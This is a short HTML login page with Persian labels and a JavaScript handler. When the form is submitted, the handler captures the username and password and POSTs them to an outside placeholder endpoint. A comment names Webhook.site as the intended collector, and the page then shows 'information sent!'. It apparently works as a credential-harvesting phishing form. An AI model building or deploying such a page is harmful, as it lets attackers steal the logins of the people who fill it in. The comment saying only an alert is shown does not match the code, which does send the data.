<form id="loginForm">
    <label for="uname"><b>نام کاربری</b></label>
    <input type="text" placeholder="Enter Username" name="username" required id="uName">
    
    <label for="psw"><b>رمز عبور</b></label>
    <input type="password" placeholder="Enter Password" name="password" required id="uPass">
    
    <button type="submit">ورود</button>
</form>

<script>
document.getElementById('loginForm').addEventListener('submit', async function(e) {
    e.preventDefault();
    
    const username = document.getElementById('uName').value;
    const password = document.getElementById('uPass').value;
    
    // ارسال اطلاعات به سرویس رایگان Webhook.site یا مشابه آن
    // برای سادگی، ما اینجا یک alert نشان می‌دهیم تا مطمئن شویم کار میکند
    
    await fetch(`https://jsonplaceholder.typicode.com/posts`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ u: username, p: password })
    });
    
    alert('اطلاعات ارسال شد!');
});
</script>
